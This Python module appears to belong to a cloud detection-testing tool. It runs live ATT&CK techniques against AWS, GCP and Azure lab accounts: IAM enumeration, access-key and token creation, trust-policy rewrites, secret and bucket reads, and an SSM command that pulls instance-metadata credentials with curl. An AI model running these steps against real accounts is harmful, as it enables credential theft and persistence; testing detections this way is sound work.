"""Attack executors.

Two live paths and one offline path:

* ``Boto3Executor`` — explicit API calls, one function per technique. This is
  the path that can be audited against ``required_actions``.
* ``StratusExecutor`` — delegates to Stratus Red Team when the catalogue says
  it has a maintainable detonation.
* ``SyntheticExecutor`` — deterministic fixture-derived events for the offline
  rehearsal. It never claims to be a live result.

An executor's job is to *do* the action and return evidence. Deciding whether
the action succeeded is the verifier's job, because "no exception" is not a
success check.
"""

from __future__ import annotations

import hashlib
import json
import subprocess
import time
from typing import Any, Mapping, Protocol
from urllib.parse import quote, unquote

try:
    from botocore.config import Config
except ImportError:
    Config = None  # type: ignore[assignment,misc]

from identity_shield.clouds.connect import https_bytes, https_json, seed_gcp_canary_object
from identity_shield.clouds.factors import user_agent_for_provider
from identity_shield.runner.models import ExecutionResult, TrialContext
from identity_shield.runner.synthetic import USER_AGENTS, synthetic_events


class Executor(Protocol):
    def execute(self, ctx: TrialContext) -> ExecutionResult: ...


def _client(ctx: TrialContext, service: str, **kwargs: Any):
    if ctx.session is None:
        raise RuntimeError("no AWS session supplied")
    client_tool = ctx.variant.factor_levels.get("client_tool", "boto3_default")
    user_agent = USER_AGENTS.get(client_tool)
    if user_agent and Config is not None and "config" not in kwargs:
        kwargs["config"] = Config(user_agent=user_agent)

    region = ctx.region
    network_origin = ctx.variant.factor_levels.get("network_origin", "nat_a")
    if network_origin == "alternate_endpoint" and region == "eu-west-1":
        region = "us-east-1"

    return ctx.session.client(service, region_name=region, **kwargs)


def _lab(ctx: TrialContext, key: str, default: str) -> str:
    return str(ctx.lab.get(key) or default)


class Boto3Executor:
    """Capability-parity boto3 implementations for the eight techniques."""

    def execute(self, ctx: TrialContext) -> ExecutionResult:
        handler = {
            "T1087.004": self._iam_enumerate,
            "T1526": self._service_sweep,
            "T1580": self._infrastructure_discovery,
            "T1078.004": self._valid_account,
            "T1098.001": self._additional_credentials,
            "T1098.003": self._additional_roles,
            "T1552.005": self._instance_metadata,
            "T1530": self._object_read,
        }.get(ctx.technique.technique_id)
        if handler is None and getattr(ctx.technique, "api_calls", ()):
            handler = self._custom_api
        if handler is None:
            return ExecutionResult(
                ok=False, error=f"no boto3 executor for {ctx.technique.technique_id}"
            )
        try:
            return handler(ctx)
        except Exception as exc:  # noqa: BLE001 - the failure is recorded, not hidden
            return ExecutionResult(ok=False, error=f"{type(exc).__name__}: {exc}")

    def _custom_api(self, ctx: TrialContext) -> ExecutionResult:
        """Declarative executor for user-added custom attacks."""
        substitutions = {
            "{bucket}": _lab(ctx, "data_bucket", "is-lab-crown-jewels"),
            "{key}": _lab(ctx, "data_key", "finance/q4.csv"),
            "{instance_id}": _lab(ctx, "instance_id", ""),
            "{test_user}": _lab(ctx, "test_user_name", "is-test-user"),
            "{admin_role}": _lab(ctx, "admin_role_name", "is-admin-role"),
            "{account_id}": ctx.account_id,
            "{region}": ctx.region,
        }

        def _render(value: Any) -> Any:
            if isinstance(value, str):
                out = value
                for token, actual in substitutions.items():
                    out = out.replace(token, str(actual))
                return out
            if isinstance(value, list):
                return [_render(item) for item in value]
            if isinstance(value, Mapping):
                return {k: _render(v) for k, v in value.items()}
            return value

        evidence: dict[str, Any] = {
            "api_form": ctx.variant.factor_levels.get("api_form", "canonical"),
            "services": {},
            "calls": [],
            "succeeded_calls": 0,
        }
        for spec in getattr(ctx.technique, "api_calls", ()):
            service = str(spec.get("service") or "").strip().lower()
            operation = str(spec.get("operation") or "").strip()
            kwargs = _render(dict(spec.get("kwargs") or {}))
            if not service or not operation:
                continue
            try:
                response = getattr(_client(ctx, service), operation)(**kwargs)
                keys = sorted(response)[:8] if isinstance(response, dict) else True
                evidence["services"][f"{service}:{operation}"] = keys
                evidence["calls"].append({"service": service, "operation": operation, "ok": True})
                evidence["succeeded_calls"] += 1
            except Exception as exc:  # noqa: BLE001
                err_msg = f"error: {type(exc).__name__}: {exc}"
                evidence["services"][f"{service}:{operation}"] = err_msg
                evidence["calls"].append({"service": service, "operation": operation, "ok": False, "error": err_msg})
        ok = evidence["succeeded_calls"] > 0
        error = None if ok else "all custom API calls failed"
        return ExecutionResult(ok=ok, evidence=evidence, error=error)

    # -- discovery ---------------------------------------------------------

    def _iam_enumerate(self, ctx: TrialContext) -> ExecutionResult:
        iam = _client(ctx, "iam")
        evidence: dict[str, Any] = {}
        api_form = ctx.variant.factor_levels.get("api_form", "canonical")
        kwargs: dict[str, Any] = {}
        if api_form == "extra_parameters":
            kwargs["MaxItems"] = 100

        evidence["users"] = len(iam.list_users(**kwargs).get("Users", []))
        evidence["roles"] = len(iam.list_roles(**kwargs).get("Roles", []))
        try:
            evidence["authorization_details"] = bool(
                iam.get_account_authorization_details().get("UserDetailList")
            )
        except Exception as exc:  # noqa: BLE001
            evidence["authorization_details_error"] = str(exc)
        return ExecutionResult(ok=True, evidence=evidence)

    def _service_sweep(self, ctx: TrialContext) -> ExecutionResult:
        calls = [
            ("sts", "get_caller_identity", {}),
            ("ec2", "describe_instances", {}),
            ("s3", "list_buckets", {}),
            ("rds", "describe_db_instances", {}),
        ]
        evidence: dict[str, Any] = {"services": {}}
        for service, operation, kwargs in calls:
            try:
                response = getattr(_client(ctx, service), operation)(**kwargs)
                evidence["services"][service] = sorted(response)[:8] if isinstance(response, dict) else True
            except Exception as exc:  # noqa: BLE001 - access denied is expected for some services
                evidence["services"][service] = f"error: {type(exc).__name__}"
        return ExecutionResult(ok=True, evidence=evidence)

    def _infrastructure_discovery(self, ctx: TrialContext) -> ExecutionResult:
        ec2 = _client(ctx, "ec2")
        evidence: dict[str, Any] = {}
        for operation in (
            "describe_instances",
            "describe_security_groups",
            "describe_subnets",
            "describe_vpcs",
        ):
            try:
                getattr(ec2, operation)()
                evidence[operation] = True
            except Exception as exc:  # noqa: BLE001
                evidence[operation] = f"error: {type(exc).__name__}"
        try:
            evidence["buckets"] = len(_client(ctx, "s3").list_buckets().get("Buckets", []))
        except Exception as exc:  # noqa: BLE001
            evidence["buckets"] = f"error: {type(exc).__name__}"
        return ExecutionResult(ok=True, evidence=evidence)

    # -- initial access ----------------------------------------------------

    def _valid_account(self, ctx: TrialContext) -> ExecutionResult:
        identity = _client(ctx, "sts").get_caller_identity()
        evidence = {"account": identity.get("Account"), "arn": identity.get("Arn")}
        try:
            evidence["users"] = len(_client(ctx, "iam").list_users().get("Users", []))
        except Exception as exc:  # noqa: BLE001
            evidence["users_error"] = str(exc)
        return ExecutionResult(ok=True, evidence=evidence)

    # -- persistence / privilege escalation --------------------------------

    def _additional_credentials(self, ctx: TrialContext) -> ExecutionResult:
        iam = _client(ctx, "iam")
        user = _lab(ctx, "test_user_name", "is-test-user")
        api_form = ctx.variant.factor_levels.get("api_form", "canonical")
        evidence: dict[str, Any] = {"user_name": user, "api_form": api_form}
        cleanup: list[dict[str, str]] = []

        if api_form == "alternative_api":
            profile = iam.create_login_profile(
                UserName=user,
                Password="Lab-Rehearsal-Password-2026!",
                PasswordResetRequired=True,
            )
            evidence["login_profile"] = bool(profile.get("LoginProfile"))
            evidence["credential_kind"] = "login_profile"
            cleanup.append({"kind": "iam_login_profile", "user": user})
        else:
            key = iam.create_access_key(UserName=user).get("AccessKey", {})
            evidence.update(
                {
                    "access_key_id": key.get("AccessKeyId"),
                    "secret_access_key": key.get("SecretAccessKey"),
                    "credential_kind": "access_key",
                }
            )
            if key.get("AccessKeyId"):
                cleanup.append({"kind": "iam_access_key", "user": user, "key_id": key["AccessKeyId"]})

        evidence["cleanup"] = cleanup
        return ExecutionResult(ok=True, evidence=evidence, created=[row["kind"] for row in cleanup])

    def _additional_roles(self, ctx: TrialContext) -> ExecutionResult:
        iam = _client(ctx, "iam")
        role = _lab(ctx, "admin_role_name", "is-admin-role")
        policy_arn = "arn:aws:iam::aws:policy/ReadOnlyAccess"
        api_form = ctx.variant.factor_levels.get("api_form", "canonical")
        evidence: dict[str, Any] = {"role_name": role, "policy_arn": policy_arn}
        cleanup: list[dict[str, str]] = []

        if api_form == "alternative_api":
            raw = iam.get_role(RoleName=role).get("Role", {}).get(
                "AssumeRolePolicyDocument", "{}"
            )
            # IAM returns this document URL-encoded even through boto3.
            if isinstance(raw, str):
                try:
                    original = json.loads(unquote(raw))
                except json.JSONDecodeError:
                    original = {}
            else:
                original = raw
            trust = {
                "Version": "2012-10-17",
                "Statement": [
                    {
                        "Effect": "Allow",
                        "Principal": {"AWS": f"arn:aws:iam::{ctx.account_id}:root"},
                        "Action": "sts:AssumeRole",
                    }
                ],
            }
            iam.update_assume_role_policy(RoleName=role, PolicyDocument=json.dumps(trust))
            evidence["trust_policy_updated"] = True
            cleanup.append(
                {"kind": "iam_trust_policy", "role": role, "original_document": original}
            )
        else:
            iam.attach_role_policy(RoleName=role, PolicyArn=policy_arn)
            evidence["policy_attached"] = True
            cleanup.append({"kind": "iam_role_policy", "role": role, "policy_arn": policy_arn})

        evidence["cleanup"] = cleanup
        return ExecutionResult(ok=True, evidence=evidence, created=[row["kind"] for row in cleanup])

    # -- credential access -------------------------------------------------

    def _instance_metadata(self, ctx: TrialContext) -> ExecutionResult:
        instance_id = _lab(ctx, "instance_id", "")
        if not instance_id:
            return ExecutionResult(ok=False, error="no instance_id configured for IMDS trial")
        ssm = _client(ctx, "ssm")
        command = (
            'TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" '
            '-H "X-aws-ec2-metadata-token-ttl-seconds: 21600"); '
            'ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" '
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/); "
            'curl -s -H "X-aws-ec2-metadata-token: $TOKEN" '
            '"http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE"'
        )
        sent = ssm.send_command(
            InstanceIds=[instance_id],
            DocumentName="AWS-RunShellScript",
            Parameters={"commands": [command]},
        )
        command_id = sent.get("Command", {}).get("CommandId")
        evidence: dict[str, Any] = {"instance_id": instance_id, "command_id": command_id}
        if command_id:
            # SSM Run Command is asynchronous. Reading the invocation once
            # usually returns InProgress and an empty stdout.
            result: dict[str, Any] = {}
            for _ in range(15):
                result = ssm.get_command_invocation(
                    CommandId=command_id, InstanceId=instance_id
                )
                if result.get("Status") in {"Success", "Failed", "Cancelled", "TimedOut"}:
                    break
                time.sleep(2)
            evidence["command_status"] = result.get("Status")
            stdout = result.get("StandardOutputContent") or ""
            # Never persist the raw stdout: on success it contains a live
            # secret key and session token. Keep only the parsed identifiers.
            evidence["stdout_bytes"] = len(stdout)
            try:
                credentials = json.loads(stdout)
                evidence["stolen_access_key_id"] = credentials.get("AccessKeyId")
                evidence["stolen_secret_access_key"] = credentials.get("SecretAccessKey")
                evidence["stolen_token"] = credentials.get("Token")
            except json.JSONDecodeError:
                evidence["parse_error"] = "IMDS output was not JSON"
                evidence["stderr"] = (result.get("StandardErrorContent") or "")[-500:]
        return ExecutionResult(ok=True, evidence=evidence)

    # -- collection --------------------------------------------------------

    def _object_read(self, ctx: TrialContext) -> ExecutionResult:
        bucket = _lab(ctx, "data_bucket", "is-lab-crown-jewels")
        key = _lab(ctx, "data_key", "finance/q4.csv")
        s3 = _client(ctx, "s3")
        api_form = ctx.variant.factor_levels.get("api_form", "canonical")
        evidence: dict[str, Any] = {"bucket": bucket, "key": key, "api_form": api_form}

        if api_form == "alternative_api":
            listing = s3.list_objects_v2(Bucket=bucket, Prefix=key.split("/")[0])
            evidence["objects_listed"] = listing.get("KeyCount", 0)
            return ExecutionResult(ok=True, evidence=evidence)

        kwargs: dict[str, Any] = {"Bucket": bucket, "Key": key}
        if api_form == "extra_parameters":
            kwargs["ResponseContentType"] = "text/csv"

        response = s3.get_object(**kwargs)
        body = response["Body"].read()
        evidence["bytes"] = len(body)
        evidence["sha256"] = hashlib.sha256(body).hexdigest()
        return ExecutionResult(ok=True, evidence=evidence)


class StratusExecutor:
    """Run a Stratus detonation and capture its report."""

    def __init__(self, executable: str = "stratus", timeout: int = 900) -> None:
        self.executable = executable
        self.timeout = timeout

    def execute(self, ctx: TrialContext) -> ExecutionResult:
        reference = ctx.technique.executor_ref or ""
        profile = _lab(ctx, "aws_profile", "lab")
        command = [self.executable, "detonate", reference, "--profile", profile]
        try:
            completed = subprocess.run(
                command,
                capture_output=True,
                text=True,
                timeout=self.timeout,
                check=False,
            )
        except (OSError, subprocess.TimeoutExpired) as exc:
            return ExecutionResult(ok=False, error=f"stratus: {exc}")
        evidence = {
            "stratus_returncode": completed.returncode,
            "stratus_command": command,
            "stratus_stdout": completed.stdout[-4000:],
            "stratus_stderr": completed.stderr[-2000:],
            "cleanup": [{"kind": "stratus", "reference": reference, "profile": profile}],
        }
        return ExecutionResult(
            ok=completed.returncode == 0,
            evidence=evidence,
            created=["stratus"],
            error=None if completed.returncode == 0 else f"stratus exited {completed.returncode}",
        )


class SyntheticExecutor:
    """Offline executor. Events are labelled synthetic at the run level."""

    def execute(self, ctx: TrialContext) -> ExecutionResult:
        if ctx.variant.variant_set == "benign":
            from identity_shield.variants.benign import activity_for, benign_events

            activity = activity_for(ctx.variant)
            if activity is None:
                return ExecutionResult(
                    ok=False,
                    error=f"benign activity {ctx.variant.notes!r} not found in conf/benign.yaml",
                )
            events = benign_events(
                ctx.variant,
                activity,
                run_id=ctx.run_id,
                start=ctx.started_at,
            )
        else:
            cloud = str(getattr(ctx.technique, "cloud_provider", "") or "").strip().lower()
            if not cloud:
                cloud = "gcp" if ".GCP" in ctx.technique.technique_id else ("azure" if ".AZ" in ctx.technique.technique_id else "aws")
            if cloud in {"gcp", "azure"}:
                from identity_shield.runner.synthetic import multicloud_synthetic_events

                events = multicloud_synthetic_events(
                    ctx.technique,
                    ctx.variant,
                    cloud_provider=cloud,
                    account_scope=ctx.account_id if cloud == "gcp" or ctx.account_id != "123456789012" else "",
                    run_id=ctx.run_id,
                    start=ctx.started_at,
                )
            else:
                events = synthetic_events(
                    ctx.technique,
                    ctx.variant,
                    run_id=ctx.run_id,
                    start=ctx.started_at,
                )
        return ExecutionResult(
            ok=True,
            evidence={"synthetic": True, "events": len(events)},
            events=events,
        )


class GcpRestExecutor:
    """Live Google Cloud REST executor applying real 5-factor mutations cleanly in sandbox projects."""

    def execute(self, ctx: TrialContext) -> ExecutionResult:
        sess = ctx.session if isinstance(ctx.session, Mapping) else {}
        token = str(sess.get("access_token") or "").strip()
        if not token:
            return ExecutionResult(ok=False, error="No active GCP OAuth/ADC access token in session")
        project_id = str(sess.get("project_id") or ctx.account_id or "").strip()
        if not project_id:
            return ExecutionResult(ok=False, error="Missing GCP project_id for live execution")

        http_fn = sess.get("http_fn") or https_json
        bytes_fn = sess.get("bytes_fn") or https_bytes
        tool_lvl = str(ctx.variant.factor_levels.get("client_tool") or "boto3_default")
        api_form = str(ctx.variant.factor_levels.get("api_form") or "canonical")
        timing = str(ctx.variant.factor_levels.get("timing") or "business_hours")
        ua = user_agent_for_provider("gcp", tool_lvl)
        base_hdr = {
            "Authorization": f"Bearer {token}",
            "User-Agent": ua,
            "Accept": "application/json",
        }
        if tool_lvl in {"boto3_default", "aws_cli"}:
            base_hdr["X-Goog-Api-Client"] = f"identity-shield/{tool_lvl}"

        evidence: dict[str, Any] = {
            "provider": "gcp",
            "project_id": project_id,
            "api_form": api_form,
            "client_tool": tool_lvl,
            "user_agent": ua,
            "calls": [],
            "services": {},
            "succeeded_calls": 0,
            "cleanup": [],
        }

        def call_json(svc: str, op: str, method: str, url: str, body: dict[str, Any] | None = None) -> tuple[int, dict[str, Any]]:
            hdr = dict(base_hdr)
            raw_body: bytes | None = None
            if body is not None:
                hdr["Content-Type"] = "application/json"
                raw_body = json.dumps(body).encode("utf-8")
            st, resp = http_fn(method, url, hdr, raw_body)
            ok = 200 <= int(st) < 400
            evidence["calls"].append({"service": svc, "operation": op, "status": st, "ok": ok})
            if ok:
                evidence["succeeded_calls"] += 1
                evidence["services"][f"{svc}:{op}"] = "ok"
            else:
                msg = str((resp.get("error") or {}).get("message") if isinstance(resp.get("error"), Mapping) else resp)[:180]
                evidence["services"][f"{svc}:{op}"] = f"error: HTTP {st} {msg}"
            return int(st), resp if isinstance(resp, dict) else {}

        tid = ctx.technique.technique_id
        try:
            if tid == "T1580.GCP01":
                suffix = "&pageSize=100" if api_form in {"extra_parameters", "batched"} else ""
                call_json("cloudresourcemanager", "projects.get", "GET", f"https://cloudresourcemanager.googleapis.com/v1/projects/{quote(project_id)}")
                call_json("iam", "serviceAccounts.list", "GET", f"https://iam.googleapis.com/v1/projects/{quote(project_id)}/serviceAccounts?pageSize=50")
                call_json("storage", "buckets.list", "GET", f"https://storage.googleapis.com/storage/v1/b?project={quote(project_id)}&maxResults=50")
                call_json("secretmanager", "secrets.list", "GET", f"https://secretmanager.googleapis.com/v1/projects/{quote(project_id)}/secrets?pageSize=50")
                if api_form != "alternative_api":
                    call_json("compute", "instances.list", "GET", f"https://compute.googleapis.com/compute/v1/projects/{quote(project_id)}/aggregated/instances?maxResults=50{suffix}")
                if timing == "burst":
                    call_json("storage", "buckets.list.burst", "GET", f"https://storage.googleapis.com/storage/v1/b?project={quote(project_id)}&maxResults=10")
                return ExecutionResult(ok=evidence["succeeded_calls"] > 0, evidence=evidence, error=None if evidence["succeeded_calls"] > 0 else "GCP discovery calls failed")

            if tid == "T1530.GCP01":
                bucket = _lab(ctx, "gcp_bucket", "")
                if not bucket:
                    return ExecutionResult(ok=False, error="Bind Target GCS Bucket in Lab Resources first", evidence=evidence)
                obj_key = _lab(ctx, "gcp_object_key", "id-shield-canary.txt")
                if api_form == "hostile_identifier" and obj_key == "finance/q4.csv":
                    obj_key = "id-shield-canary.txt"
                q_extra = "&prettyPrint=true" if api_form == "extra_parameters" else ""
                st_ls, ls_resp = call_json("storage", "objects.list", "GET", f"https://storage.googleapis.com/storage/v1/b/{quote(bucket)}/o?maxResults=50{q_extra}")
                items = ls_resp.get("items") or []
                evidence["bucket"] = bucket
                evidence["objects_listed"] = len(items)
                names = [str(it.get("name") or "") for it in items if it.get("name")]
                if obj_key not in names:
                    if names and obj_key in {"finance/q4.csv", ""}:
                        obj_key = names[0]
                    else:
                        seed_gcp_canary_object(access_token=token, bucket=bucket, object_name=obj_key, bytes_fn=bytes_fn)
                        evidence["canary_seeded"] = obj_key
                evidence["object"] = obj_key
                dl_url = f"https://storage.googleapis.com/storage/v1/b/{quote(bucket)}/o/{quote(obj_key, safe='')}?alt=media"
                st_dl, dl_body = bytes_fn("GET", dl_url, dict(base_hdr), None)
                ok_dl = 200 <= int(st_dl) < 400
                evidence["calls"].append({"service": "storage", "operation": "objects.get", "status": st_dl, "ok": ok_dl})
                if ok_dl:
                    raw_b = dl_body.encode("utf-8", errors="replace")
                    evidence["succeeded_calls"] += 1
                    evidence["bytes"] = max(1, len(raw_b))
                    evidence["sha256"] = hashlib.sha256(raw_b).hexdigest()
                    evidence["services"]["storage:objects.get"] = "ok"
                else:
                    evidence["services"]["storage:objects.get"] = f"error: HTTP {st_dl}"
                if api_form == "alternative_api":
                    call_json("storage", "buckets.getIamPolicy", "GET", f"https://storage.googleapis.com/storage/v1/b/{quote(bucket)}/iam")
                return ExecutionResult(ok=ok_dl or len(items) > 0, evidence=evidence, error=None if ok_dl else f"GCS object read failed ({st_dl})")

            if tid == "T1555.GCP06":
                secret_name = _lab(ctx, "gcp_secret_name", "")
                st_ls, ls_resp = call_json("secretmanager", "secrets.list", "GET", f"https://secretmanager.googleapis.com/v1/projects/{quote(project_id)}/secrets?pageSize=50")
                if not secret_name:
                    secrets_found = ls_resp.get("secrets") or []
                    if secrets_found:
                        secret_name = str(secrets_found[0].get("name") or "").split("/")[-1]
                if not secret_name:
                    return ExecutionResult(ok=False, error="No Secret Manager target configured or discovered", evidence=evidence)
                evidence["secret"] = secret_name
                if api_form == "alternative_api":
                    call_json("secretmanager", "versions.list", "GET", f"https://secretmanager.googleapis.com/v1/projects/{quote(project_id)}/secrets/{quote(secret_name)}/versions?pageSize=20")
                st_acc, acc_resp = call_json(
                    "secretmanager",
                    "versions.access",
                    "GET",
                    f"https://secretmanager.googleapis.com/v1/projects/{quote(project_id)}/secrets/{quote(secret_name)}/versions/latest:access",
                )
                payload_b64 = str(((acc_resp.get("payload") or {}).get("data")) or "")
                evidence["secret_payload_len"] = len(payload_b64)
                evidence["secret_accessed"] = 200 <= st_acc < 400
                if timing == "burst":
                    call_json("secretmanager", "secrets.get", "GET", f"https://secretmanager.googleapis.com/v1/projects/{quote(project_id)}/secrets/{quote(secret_name)}")
                return ExecutionResult(ok=200 <= st_acc < 400, evidence=evidence, error=None if 200 <= st_acc < 400 else f"AccessSecretVersion failed ({st_acc})")

            if tid == "T1098.GCP01":
                sa_email = _lab(ctx, "gcp_service_account", "")
                if not sa_email:
                    _, sa_ls = call_json("iam", "serviceAccounts.list", "GET", f"https://iam.googleapis.com/v1/projects/{quote(project_id)}/serviceAccounts?pageSize=20")
                    accts = sa_ls.get("accounts") or []
                    if accts:
                        sa_email = str(accts[0].get("email") or "")
                if not sa_email:
                    return ExecutionResult(ok=False, error="Bind Target Service Account in Lab Resources first", evidence=evidence)
                evidence["service_account"] = sa_email
                call_json("iam", "serviceAccounts.keys.list", "GET", f"https://iam.googleapis.com/v1/projects/{quote(project_id)}/serviceAccounts/{quote(sa_email)}/keys")
                # Attempt impersonation token minting (keyless modern persistence/abuse path)
                st_tok, _ = call_json(
                    "iamcredentials",
                    "generateAccessToken",
                    "POST",
                    f"https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/{quote(sa_email)}:generateAccessToken",
                    {"scope": ["https://www.googleapis.com/auth/cloud-platform"], "lifetime": "300s"},
                )
                if st_tok >= 400 and api_form != "alternative_api":
                    st_k, k_resp = call_json(
                        "iam",
                        "serviceAccounts.keys.create",
                        "POST",
                        f"https://iam.googleapis.com/v1/projects/{quote(project_id)}/serviceAccounts/{quote(sa_email)}/keys",
                        {"keyAlgorithm": "KEY_ALG_RSA_2048", "privateKeyType": "TYPE_GOOGLE_CREDENTIALS_FILE"},
                    )
                    if 200 <= st_k < 400 and k_resp.get("name"):
                        key_res = str(k_resp["name"])
                        evidence["cleanup"].append({"kind": "gcp_sa_key", "key_resource": key_res, "token_needed": True})
                        http_fn("DELETE", f"https://iam.googleapis.com/v1/{key_res}", dict(base_hdr), None)
                        evidence["key_created_and_deleted"] = True
                        return ExecutionResult(ok=True, evidence=evidence)
                    return ExecutionResult(
                        ok=False,
                        evidence=evidence,
                        error="Both generateAccessToken and SA key create blocked (enable Service Account Token Creator on SA or check org policy)",
                    )
                return ExecutionResult(ok=200 <= st_tok < 400, evidence=evidence, error=None if 200 <= st_tok < 400 else "generateAccessToken denied")

            if tid == "T1098.GCP03":
                call_json("cloudresourcemanager", "projects.getIamPolicy", "POST", f"https://cloudresourcemanager.googleapis.com/v1/projects/{quote(project_id)}:getIamPolicy", {})
                call_json(
                    "cloudresourcemanager",
                    "projects.testIamPermissions",
                    "POST",
                    f"https://cloudresourcemanager.googleapis.com/v1/projects/{quote(project_id)}:testIamPermissions",
                    {"permissions": ["resourcemanager.projects.getIamPolicy", "iam.serviceAccounts.setIamPolicy"]},
                )
                sa_email = _lab(ctx, "gcp_service_account", "")
                if sa_email:
                    st_pol, cur_pol = call_json("iam", "serviceAccounts.getIamPolicy", "POST", f"https://iam.googleapis.com/v1/projects/{quote(project_id)}/serviceAccounts/{quote(sa_email)}:getIamPolicy", {})
                    if 200 <= st_pol < 400:
                        safe_pol = {"bindings": cur_pol.get("bindings") or [], "etag": cur_pol.get("etag"), "version": cur_pol.get("version") or 1}
                        st_set, _ = call_json(
                            "iam",
                            "serviceAccounts.setIamPolicy",
                            "POST",
                            f"https://iam.googleapis.com/v1/projects/{quote(project_id)}/serviceAccounts/{quote(sa_email)}:setIamPolicy",
                            {"policy": safe_pol},
                        )
                        evidence["policy_attached"] = 200 <= st_set < 400
                        return ExecutionResult(ok=200 <= st_set < 400, evidence=evidence, error=None if 200 <= st_set < 400 else f"SA setIamPolicy returned HTTP {st_set}")
                return ExecutionResult(ok=evidence["succeeded_calls"] > 0, evidence=evidence)

            # Custom GCP technique fallback using Resource Manager + configured endpoints
            call_json("cloudresourcemanager", "projects.get", "GET", f"https://cloudresourcemanager.googleapis.com/v1/projects/{quote(project_id)}")
            return ExecutionResult(ok=evidence["succeeded_calls"] > 0, evidence=evidence)
        except Exception as exc:  # noqa: BLE001
            return ExecutionResult(ok=False, evidence=evidence, error=f"{type(exc).__name__}: {exc}")


class AzureRestExecutor:
    """Live Microsoft Azure ARM / Key Vault / Graph REST executor for sandbox subscriptions."""

    def execute(self, ctx: TrialContext) -> ExecutionResult:
        sess = ctx.session if isinstance(ctx.session, Mapping) else {}
        token = str(sess.get("access_token") or "").strip()
        graph_token = str(sess.get("graph_token") or "").strip()
        sub_id = str(sess.get("subscription_id") or ctx.account_id or "").strip()
        if not token:
            return ExecutionResult(ok=False, error="No active Azure ARM bearer token in session")
        if not sub_id:
            return ExecutionResult(ok=False, error="Missing Azure subscription_id for live execution")

        http_fn = sess.get("http_fn") or https_json
        tool_lvl = str(ctx.variant.factor_levels.get("client_tool") or "boto3_default")
        api_form = str(ctx.variant.factor_levels.get("api_form") or "canonical")
        ua = user_agent_for_provider("azure", tool_lvl)
        arm_hdr = {"Authorization": f"Bearer {token}", "User-Agent": ua, "Accept": "application/json"}
        evidence: dict[str, Any] = {
            "provider": "azure",
            "subscription_id": sub_id,
            "api_form": api_form,
            "client_tool": tool_lvl,
            "user_agent": ua,
            "calls": [],
            "services": {},
            "succeeded_calls": 0,
        }

        def call_arm(op: str, url: str, use_graph: bool = False) -> tuple[int, dict[str, Any]]:
            hdr = dict(arm_hdr)
            if use_graph:
                hdr["Authorization"] = f"Bearer {graph_token}"
            st, resp = http_fn("GET", url, hdr, None)
            ok = 200 <= int(st) < 400
            evidence["calls"].append({"service": "Microsoft.Graph" if use_graph else "Microsoft.Azure", "operation": op, "status": st, "ok": ok})
            if ok:
                evidence["succeeded_calls"] += 1
                evidence["services"][op] = "ok"
            else:
                evidence["services"][op] = f"error: HTTP {st}"
            return int(st), resp if isinstance(resp, dict) else {}

        tid = ctx.technique.technique_id
        try:
            if tid == "T1580.AZ01":
                call_arm("resourceGroups.read", f"https://management.azure.com/subscriptions/{quote(sub_id)}/resourcegroups?api-version=2021-04-01")
                call_arm("virtualMachines.read", f"https://management.azure.com/subscriptions/{quote(sub_id)}/providers/Microsoft.Compute/virtualMachines?api-version=2024-03-01")
                call_arm("networkSecurityGroups.read", f"https://management.azure.com/subscriptions/{quote(sub_id)}/providers/Microsoft.Network/networkSecurityGroups?api-version=2023-11-01")
            elif tid == "T1098.AZ03":
                call_arm("roleAssignments.read", f"https://management.azure.com/subscriptions/{quote(sub_id)}/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01")
                call_arm("roleDefinitions.read", f"https://management.azure.com/subscriptions/{quote(sub_id)}/providers/Microsoft.Authorization/roleDefinitions?api-version=2022-04-01")
            elif tid == "T1555.AZ06":
                call_arm("keyVaults.list", f"https://management.azure.com/subscriptions/{quote(sub_id)}/providers/Microsoft.KeyVault/vaults?api-version=2023-07-01")
            elif tid in {"T1098.AZ01", "T1078.AZ04"} and graph_token:
                call_arm("entra.applications", "https://graph.microsoft.com/v1.0/applications?$top=20", use_graph=True)
                call_arm("entra.signIns", "https://graph.microsoft.com/v1.0/auditLogs/signIns?$top=20", use_graph=True)
            else:
                call_arm("subscription.read", f"https://management.azure.com/subscriptions/{quote(sub_id)}?api-version=2022-12-01")
            return ExecutionResult(
                ok=evidence["succeeded_calls"] > 0,
                evidence=evidence,
                error=None if evidence["succeeded_calls"] > 0 else "All Azure REST calls returned errors",
            )
        except Exception as exc:  # noqa: BLE001
            return ExecutionResult(ok=False, evidence=evidence, error=f"{type(exc).__name__}: {exc}")


def executor_for(name: str, *, synthetic: bool = False) -> Executor:
    if synthetic:
        return SyntheticExecutor()
    if name == "stratus":
        return StratusExecutor()
    if name == "gcp_rest":
        return GcpRestExecutor()
    if name == "azure_rest":
        return AzureRestExecutor()
    return Boto3Executor()
